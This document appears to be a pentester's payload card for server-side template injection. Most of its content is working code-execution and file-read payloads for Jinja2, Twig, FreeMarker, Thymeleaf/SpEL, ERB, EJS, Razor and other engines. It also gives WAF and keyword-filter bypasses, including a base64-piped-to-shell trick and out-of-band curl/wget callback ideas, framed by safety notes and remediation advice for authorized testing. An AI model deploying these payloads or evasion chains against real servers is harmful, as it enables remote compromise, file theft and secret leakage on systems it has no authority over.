# Payload Card — Server-Side Template Injection (SSTI)

> **Use with:** [vulns/10-ssti.md](../vulns/10-ssti.md) · [vulns/09-command-injection.md](../vulns/09-command-injection.md) · [chains/04-lfi-to-rce.md](../chains/04-lfi-to-rce.md) · **Safety:** Start with arithmetic probes; prove template evaluation with minimal output; RCE only in labs/authorized scope with benign marker commands (`id`/`whoami`/hostname) and no persistence; don't read real user data or secrets beyond minimal proof.

---

## 0. Quick workflow

```text
1. Inject probes into every rendered/template field: name, subject, email/invoice templates, PDF generator, 
   error pages, custom pages, filename previews, notifications, i18n strings, search, feedback forms
2. Detection probes (arithmetic) — distinguish evaluation from reflection or client-side frameworks:
   {{7*7}} → 49          (Jinja2, Twig, Nunjucks)
   ${7*7} → 49           (FreeMarker, JSP EL)
   #{7*7} → 49           (SpEL/Thymeleaf expressions, Slim, Pug)
   <%= 7*7 %> → 49       (ERB, EJS, JSP)
   [[${7*7}]] → 49       (Thymeleaf inlined expression)
   <#assign x=7*7>${x} → 49   (FreeMarker)
   @(7*7) → 49           (Razor)
   {{7*'7'}} → Jinja2: 7777777; Twig: 49   (key discriminator)
3. Identify engine; use engine-specific syntax
4. Minimal impact proof: version/env; id/whoami in lab/authorized; read files/secrets carefully/redacted
5. RCE only per authorized scope; benign marker; cleanup; report
6. Remediation: no user-built templates; sandbox/logic-less engines; input validation
```

---

## 1. Detection probes

```text
{{7*7}}              (Jinja2, Twig, Nunjucks)
{{7*'7'}}            (Jinja2: 7777777; Twig: 49)
${7*7}               (FreeMarker, JSP EL)
#{7*7}               (SpEL/Thymeleaf, Slim, Pug)
<%= 7*7 %>           (ERB, EJS, JSP)
[[${7*7}]]           (Thymeleaf inlined)
<#assign x=7*7>${x}  (FreeMarker)
@(7*7)               (Razor)
{{= 7*7}}            (doT)
[% 7*7 %]            (Template Toolkit)
${"freemarker.template.utility.Execute"?new()("id")}   (FreeMarker; lab/authorized)
```

**Engine identification table:**

| Engine | Probe result | Key syntax features |
|---|---|---|
| **Jinja2** (Python) | `{{7*7}}` → `49`; `{{7*'7'}}` → `7777777` | `{{ config }}`, `{{ __class__ }}`, `lipsum.__globals__`, `cycler.__init__.__globals__.os` |
| **Twig** (PHP) | `{{7*7}}` → `49`; `{{7*'7'}}` → `49` | Legacy Twig 1.x: `{{ _self.env.registerUndefinedFilterCallback('system') }}`; callable-string gadgets such as `['id']|map('system')|join` work only on unsandboxed Twig versions that still accept non-Closure callables (deprecated since 3.15; rejected in sandbox) |
| **Nunjucks** (JS) | `{{7*7}}` → `49`; `{{7*'7'}}` → `49`; `{{range(0,5)|join(',')}}` → `0,1,2,3,4` | `range`, `cycler`, `joiner`; sandboxed by default in newer versions |
| **Freemarker** (Java) | `${7*7}` → `49`; `<#assign x=7*7>${x}` → `49` | `${"freemarker.template.utility.Execute"?new()("id")}`, `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` |
| **Velocity** (Java) | `#set($x=7*7)$x` → `49` | `#set($x=''.class.forName('java.lang.Runtime'))` etc. (older); `$class.inspect` |
| **Spring EL / SpEL** | `${7*7}` → `49`; `#{7*7}` → `49` | `T(java.lang.Runtime).getRuntime().exec('id')`, Thymeleaf `__${...}__` preprocessing |
| **Thymeleaf** (Java) | `[[${7*7}]]` → `49`; `__${7*7}__` | `__${T(java.lang.Runtime)...}__::.x`, `th:text`, preprocessing injection in fragments/link expressions |
| **ERB** (Ruby) | `<%= 7*7 %>` → `49` | `<%= system('id') %>`, `<%= `id` %>`, `<%= IO.popen('id').read %>` |
| **Slim** (Ruby) | `#{7*7}` → `49`; `#{ 7*7 }` | `#{ ... }` interpolation; `- code` control lines |
| **EJS** (Node) | `<%= 7*7 %>` → `49` | `<%= global.process.mainModule.require('child_process').execSync('id') %>`, settings `outputFunctionName` (via prototype pollution/options) |
| **Pug/Jade** (Node) | `#{7*7}` → `49`; `= 7*7` | `- var x = ...`, `#{...}`, `!{...}`; compile options gadgets (`pretty`, `compileDebug`) |
| **Handlebars** (Node) | `{{7*7}}` is not evaluated as arithmetic (path lookup or parse error) | Logic-less; needs a helper or prototype-pollution gadget; older versions had `constructor`/`lookup` RCE gadgets (patched); otherwise limited to the helper surface |
| **doT** (JS) | `{{= 7*7}}` → `49` | `{{= ... }}`, `{{ ... }}` JS eval |
| **Razor** (.NET) | `@(7*7)` → `49`; `@{...}` | `@System.Diagnostics.Process.Start(...)`; ASP.NET Core Razor runtime compilation |
| **Dust / Marko / others** | vary | Check docs for syntax |

If arithmetic evaluates but with no engine match, observe escaping/whitespace behavior and errors (stack traces reveal engine/version); test known engine payloads cautiously.

---

## 2. Engine-specific exploitation (lab/authorized scope)

### 2.1 Jinja2 (Python)

**Basic info:**

```jinja2
{{ config }}
{{ config.items() }}
{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__['os'].popen('id').read() }}
{{ namespace.__init__.__globals__.os.popen('id').read() }}
{{ ''.__class__.__mro__[1].__subclasses__() }}
```

**Find usable subclasses (Python):**

```jinja2
{{ ''.__class__.__mro__[1].__subclasses__() }}
{{ cycler.__init__.__globals__.os.popen('id').read() }}
```

Then `os` via `cycler`/`lipsum`/`joiner`/`namespace` (available in standard Jinja globals). Common RCE one-liners (benign marker preferred, e.g., `echo 7*7` or `id`):

```jinja2
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__['os'].popen('id').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

**Bypasses when `.`/`_`/quotes filtered:**

```jinja2
{{ (request['application']['__globals__']['__builtins__']['__import__'])('os').popen('id').read() }}
{{ ''|attr('__class__')|attr('__mro__') }}
{{ cycler['__init__']['__globals__'] }}
{{ (lipsum|attr('__globals__'))['os'].popen('id').read() }}
{{ ''['__class__'] }}
{{ '%c'|format(95) }}          (char building; build strings without underscores/quotes)
{{ request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f') }}
```

**Filters/functions available by default in many apps:** `config`, `request`, `session`, `g`, `url_for`, `get_flashed_messages`, `cycler`, `joiner`, `namespace`, `lipsum`, `range`, `dict`. Flask-specific context (`request.application`, `url_for.__globals__`) often provides `os`/`sys`/`__builtins__`.

**File read via SSTI:**

```jinja2
{{ get_flashed_messages.__globals__.__builtins__.open('/etc/hostname').read() }}
{{ cycler.__init__.__globals__.os.popen('cat /etc/hostname').read() }}
```

**SSTI → Python RCE filter bypass (Flask/Werkzeug):** WAFs block `__class__`/`os`/`popen`; build the chain from request parameters and `|attr`:

```jinja2
{{ (cycler|attr(request.args.a)|attr(request.args.b)|attr(request.args.c)|attr(request.args.d))(request.args.cmd)|attr(request.args.e)() }}
```

with `a=__init__&b=__globals__&c=os&d=popen&e=read&cmd=id`. `popen('id')` returns a file object; `read()` returns its output. URL-encode the parameter values and test against the target's Jinja version in a lab.

**Sandbox escape:** Jinja `SandboxedEnvironment` bypasses depend on version and exposed objects; look for `__subclasses__`, `format`/`format_map` attribute leaks, `|attr`, `cycler`/`lipsum` globals. Use research (Jinja sandbox escape CVEs/write-ups) and lab reproduction.

### 2.2 Twig (PHP)

```twig
{{7*7}}
{{7*'7'}}
{{ _self.env.registerUndefinedFilterCallback("system") }}{{ _self.env.getFilter("id") }}   (legacy Twig 1.x only; `_self.env` is not available on modern Twig)
{{ ['id']|map('system')|join }}                 (unsandboxed Twig still accepting string callables; deprecated since Twig 3.15)
{{ ['/etc/hostname']|map('file_get_contents')|join }}   (same conditions)
{{ app.request.server.all|join(',') }}          (Symfony context; exposes server variables)
```

- **Version/configuration matters.** `_self.env` access is a legacy Twig 1.x vector and does not exist on modern Twig. In unsandboxed Twig 3.x, `map`/`filter`/`sort` still accept a string callable in place of an arrow function, but that is deprecated since Twig 3.15, rejected in sandbox mode, and removed for these arguments in Twig 4.0. Normal modern syntax uses arrow functions (`map(v => ...)`), which only call functions the template environment actually exposes.
- With the sandbox enabled, only allow-listed filters/functions/tags and permitted methods are callable. Check custom Twig extensions, allowed tags, and exposed Symfony services (`app`) in a lab matching the target's Twig version.
- Twig SSTI in Symfony/Drupal: check `app`/`container`/`request` services exposed to templates; `{{ app.request.server.get('PATH') }}` can leak configuration in permissive contexts. Drupal's Twig sandbox differs.

### 2.3 Freemarker (Java)

```freemarker
${7*7}
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
${"freemarker.template.utility.Execute"?new()("id")}
${"freemarker.template.utility.ObjectConstructor"?new()("java.lang.ProcessBuilder","id").start()}
<#assign ob="freemarker.template.utility.ObjectConstructor"?new()>
${ob("java.lang.ProcessBuilder",["id"]).start()}
```

- `?new()` is controlled by the configured `TemplateClassResolver`: `UNRESTRICTED_RESOLVER` allows any class, `SAFER_RESOLVER` blocks `ObjectConstructor`, `Execute`, and `JythonRuntime`, and `ALLOWS_NOTHING_RESOLVER` blocks every `?new()` call. Check the resolver configuration in a lab rather than assuming a default.
- File read: `<#assign is=ob("java.io.FileInputStream","/etc/hostname")>` etc. (lab).
- Framework context: Confluence OGNL is separate (Struts/Confluence; see research).

### 2.4 Spring EL / Thymeleaf / Spring (Java)

```text
${7*7}
#{7*7}
*{7*7}
${T(java.lang.Runtime).getRuntime().exec('id')}
${T(java.lang.Runtime).getRuntime().exec(new String(new byte[]{...}))}       (avoid string filters; byte arrays)
${T(java.lang.Thread).sleep(3000)}                                           (blind detection)
${''.getClass().forName('java.lang.Runtime').getMethod('getRuntime',null).invoke(null,null).exec('id')}   (older/reflection)
__${7*7}__::.x                                                               (Thymeleaf preprocessing probe)
__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x
${T(java.lang.Runtime).getRuntime().exec('id')}
```

- **Thymeleaf:** injection in `th:text`/`th:href`/fragment expressions with `__${...}__` preprocessing; `[[${...}]]` inlined expressions. View manipulation/SSTI in Thymeleaf fragments; recent CVE-style payloads exist (e.g., `__${T(java.lang.Runtime)...}__::.x` in sorting/fragment params).
- **Spring DataBinder / SpEL in params:** `class.module.classLoader...` (Spring4Shell style) separate; `#{}` in JSP EL / SpEL contexts.
- **JSP EL:** `${pageContext.request...}` / EL 3.0 method invocation; usually limited unless EL in attribute value processed.
- **Smarty (PHP):** `{$smarty.version}`; PHP functions are callable as modifiers (`{"id"|system}`, `{"id"|shell_exec}`); `{fetch file='/etc/passwd'}` reads files; `{php}...{/php}` only works in Smarty 2 (removed in Smarty 3). Smarty's security policy can restrict PHP functions, modifiers, streams, and tags.
- **Mako (Python):** `${7*7}`, `${self.module.cache.util.os.popen('id').read()}`, `${__import__('os').popen('id').read()}`.
- **Tornado templates:** `{{7*7}}`, `{% import os %}{{os.popen('id').read()}}`.
- **Django templates:** logic-less; `{{7*7}}` renders literal; limited tags `{% debug %}`, `{% load ... %}` custom tags; SSTI rare unless custom tags or `{% include %}`/template path injection; `{{ settings.SECRET_KEY }}` context leaks possible if objects exposed; no arbitrary RCE by default.
- **Go templates (`text/template`/`html/template`):** `{{7*7}}` not valid; arithmetic via built-in `len`/`printf`; can call methods on exposed objects (e.g., `{{.}}` reveals struct; `{{printf "%s" ...}}`); no arbitrary code execution usually, but can read fields/methods exposed to template; check exposed functions.
- **Ruby ERB/Slim:** `<%= system('id') %>`, `<%= IO.popen('id').read %>`, `<%= `id` %>`, `<%= File.read('/etc/hostname') %>`; Slim executes Ruby in control lines (`- system('id')`) and interpolates with `#{...}` (`#{system('id')}`).
- **Node EJS/Pug:** `<%= global.process.mainModule.require('child_process').execSync('id') %>` or `<%= process.mainModule.require('child_process').execSync('id') %>` (Node server-side globals); `<%= this.constructor.constructor('return process')().mainModule.require('child_process').execSync('id') %>` when direct globals are filtered. EJS `settings['view options']` injection via `outputFunctionName` (CVE-2022-29078 style) requires user input to reach render options, often combined with prototype pollution.
- **Handlebars (Node):** logic-less; RCE requires a helper or a gadget chain (historical `constructor`/`lookup` payloads were patched). Modern versions are safe by default unless the app registers dangerous helpers or is vulnerable to prototype pollution.
- **doT:** doT compiles templates to JavaScript functions, so Node globals are reachable: `{{= process.mainModule.require('child_process').execSync('id') }}`.
- **Razor (.NET):** `@(7*7)`, `@{ System.Diagnostics.Process.Start("cmd", "/c whoami"); }`, `@System.IO.File.ReadAllText("/etc/passwd")` (if runtime compilation enabled for user content).

---

## 3. Where SSTI hides

- **Email/notification templates:** user-controlled name/company values inserted into templates compiled server-side; variable interpolation is safe, but custom templates or template-editing fields available to users/admins can produce SSTI.
- **PDF/invoice/report generators:** templates with user fields (e.g., invoice notes, company name); HTML-to-PDF engines may evaluate template syntax if using template engine; test fields reflected in generated PDF.
- **Subject/name fields reflected in templates:** `{{7*7}}` in profile name appears as 49 in email/PDF/page → SSTI, not just XSS.
- **Custom pages/CMS/email designer/preview:** template preview/edit features (admin-only often) — SSTI → RCE.
- **Error pages:** frameworks that render error messages through the template engine can evaluate template syntax in a path or parameter that ends up in the error message (for example, a 404 path rendered with `{{7*7}}`); test error routes as template surfaces.
- **Search/filters/sorting:** sort or filter parameters interpolated into template expressions or view names, and Thymeleaf fragment expressions (`__${...}__`); also test view-name manipulation and template selection parameters.
- **Filename/format strings:** user-controlled templates in document generation.
- **Client-side template injection (CSTI):** Angular/Vue expressions in user-controlled HTML (`{{constructor.constructor('alert(1)')()}}`) — browser-side, separate from SSTI; see [vulns/19-prototype-pollution-client-side.md](../vulns/19-prototype-pollution-client-side.md). Don't confuse with server-side.
- **Server-side JS prototype pollution + template engine gadget:** EJS/Pug/Handlebars RCE via polluted options ([vulns/19](../vulns/19-prototype-pollution-client-side.md)).

---

## 4. Filter / WAF bypasses

| Filter | Bypass ideas |
|---|---|
| Blocks `{{`/`${`/`<%` | Try alternate syntax for the same engine and alternate template surfaces: whitespace/newlines inside delimiters (`{{\n7*7}}`), alternate delimiters if the app configures them (Smarty `{...}`, ERB `<%= %>`, FreeMarker `${...}`/`<#...>`), nested expressions, and other fields that render through the same engine. URL-encoding/Unicode and HTTP-layer tricks help only when the WAF decodes differently from the engine; see [bypass/00](../bypass/00-waf-filter-bypass.md) |
| Blocks keywords `class`, `os`, `system`, `popen`, `__` | Build strings without the blocked keyword: request parameters (`request.args.a`), `|attr` chains, hex/Unicode escapes (`\x5f\x5fclass\x5f\x5f`), concatenation (`'cl'~'ass'` in Twig, `'cl'+'ass'` in JS, `'cl' 'ass'` in Python), `format`/`join` filters, bracket access, and base64/char helpers. In PHP Twig, `['sys'~'tem']` and `('sys'~'tem')` build callable names; `map('system')` accepts a callable string when the environment is not sandboxed |
| Blocks dots | Bracket notation (`['__class__']`), `|attr('...')`, `request['application']`, `['__getitem__']`; in Jinja, `|attr` and `|map` still require parentheses for their arguments, so use bracket access or request parameters to avoid dots |
| Blocks quotes | Use request parameters (`request.args.x`), hex/Unicode escapes, backticks (ERB/JS), `CHAR()` equivalents, `dict(a=...)` keyword arguments, or `'%c'|format(95)` to build characters. In Twig, quote-free strings can come from request parameters or registered helpers |
| Blocks parentheses | Ruby engines (ERB/Slim) allow method calls without parentheses (`<%= system 'id' %>`, `<%= IO.popen 'id' %>`); JavaScript engines accept tagged template calls (`` execSync`id` ``). In Jinja/Twig/FreeMarker, function calls still use parentheses, so use directives/tags that execute code without a call (Slim `-`, ERB `<%= %>`, Pug `-`), or bypass the WAF with encoding/alternate syntax |
| FreeMarker `?new` blocked | The configured `TemplateClassResolver` restricts class resolution; `SAFER_RESOLVER` blocks `Execute`/`ObjectConstructor`/`JythonRuntime`, and `ALLOWS_NOTHING_RESOLVER` blocks all `?new()` calls. Check exposed data-model objects and `?api` (only when `api_builtin_enabled=true`); do not assume `?new` works on hardened FreeMarker |
| Sandboxed Jinja/Twig | Jinja's `SandboxedEnvironment` blocks unsafe attributes (`__class__`, `__globals__`) and `|attr` on them; older versions had `format`/`format_map` and `|attr` bypasses. `lipsum`/`cycler` globals exist in sandboxed environments, but their `__globals__` is blocked in patched versions. Flask's default `render_template_string` environment is not sandboxed. Twig's sandbox requires callables to be `Closure`s and restricts tags/filters; look for version-specific sandbox escapes |
| WAF blocks `id`/`whoami` command | For proof, use a benign output command (`echo 7f3a`, `uname`, `hostname`); for blind detection, use a short `sleep` or a callback (`curl`/`wget`/`nslookup $COLLAB`). Assemble blocked command names with shell quoting (`'i''d'`), base64 decode (`echo aWQ=|base64 -d|sh`), `${IFS}` for spaces, or wildcards (`/???/??`) |
| SSTI blocked in one field | Try other template surfaces: email subject/body, PDF fields, invite messages, company name, notification templates, export templates, custom domain branding, API fields returned via error pages |
| Engine identifies but no RCE | File read/info disclosure only (config/secrets) may be possible; chain with other bugs ([chains/04](../chains/04-lfi-to-rce.md)); check sandbox escapes for the specific version in labs |

For RCE detection without direct output, use time-based (`sleep 3`/`Thread.sleep(3000)`) or OOB callback (`curl`/`wget`/`nslookup`/`ping $COLLAB` or Java `URL(...).openStream()`), then confirm with benign marker command in authorized scope.

---

## 5. Proving impact safely

- **SSTI confirmed:** `{{7*7}}` → `49` on target rendering (or math in output/PDF), with exact request/field. Show arithmetic result in the actual rendered output (page/email/PDF), not just source reflection.
- **Engine ID:** discriminator (`{{7*'7'}}` Jinja 7777777 vs Twig 49, `${7*7}` Freemarker, `<%=7*7%>` EJS/ERB, `@(7*7)` Razor) + stack/version from error if available. Note evidence.
- **Impact:** read-only info (config/env/version) minimal; RCE only with benign command (`id`/`whoami`/marker), no reverse shells/persistence; clean up any files; do not exfiltrate real user data/secrets beyond minimal redacted proof.
- **Blind SSTI:** time delay (`sleep`) or callback DNS/HTTP; count attempts; avoid heavy loops (DoS).
- **Severity:** SSTI with RCE = Critical; SSTI with file read/secrets = High/Critical; arithmetic-only with sandbox blocking deeper access = Medium/High (proves template injection, potential); CSTI/XSS separate.
- **Remediation reminder:** never compile user input as templates; use logic-less templates or strict sandbox; context-aware escaping; pass user data as variables only.

---

## 6. Tooling and references

- [vulns/10-ssti.md](../vulns/10-ssti.md) — full methodology, remediation, engine table
- [vulns/09-command-injection.md](../vulns/09-command-injection.md), [chains/04-lfi-to-rce.md](../chains/04-lfi-to-rce.md), [payloads/command-injection.md](command-injection.md)
- PortSwigger Web Security Academy SSTI labs (ERB, FreeMarker, Handlebars, and other engines/contexts); **tplmap** (dated; useful for lab triage) and Burp SSTI scanner extensions; PayloadsAllTheThings — Server Side Template Injection; HackTricks SSTI; OWASP SSTI Prevention; CWE-94/CWE-1336.
- PortSwigger Research: "Server-side template injection in a sandboxed environment" / "Jinja2 SSTI" write-ups; Twig/Freemarker/Thymeleaf CVE research (e.g., Thymeleaf view manipulation).
- Engine docs: Jinja2 security, Twig sandbox, FreeMarker `TemplateClassResolver`, Thymeleaf/Spring EL, EJS/Pug security.
